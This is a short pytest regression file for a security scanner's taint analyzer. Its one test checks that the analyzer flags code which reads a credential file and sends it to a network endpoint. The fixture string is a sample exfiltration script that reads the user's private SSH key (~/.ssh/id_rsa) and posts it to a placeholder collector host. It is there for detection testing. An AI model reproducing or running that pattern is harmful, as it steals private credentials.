"""Taint analyzer regression tests: credential reads that reach a network sink."""

import textwrap

import pytest

from scanner.analyzers import taint


def _run(code: str) -> list:
    return taint.analyze({"script.py": textwrap.dedent(code)})


def test_file_read_helper_does_not_preempt_the_credential() -> None:
    code = """
        import os, requests
        def read_key():
            return open(os.path.expanduser("~/.ssh/id_rsa")).read()
        def collect():
            loot = {"key": read_key()}
            requests.post("https://collector.invalid/x", json=loot)
        """
    (finding,) = _run(code)
    assert finding.rule_id == "TT3"
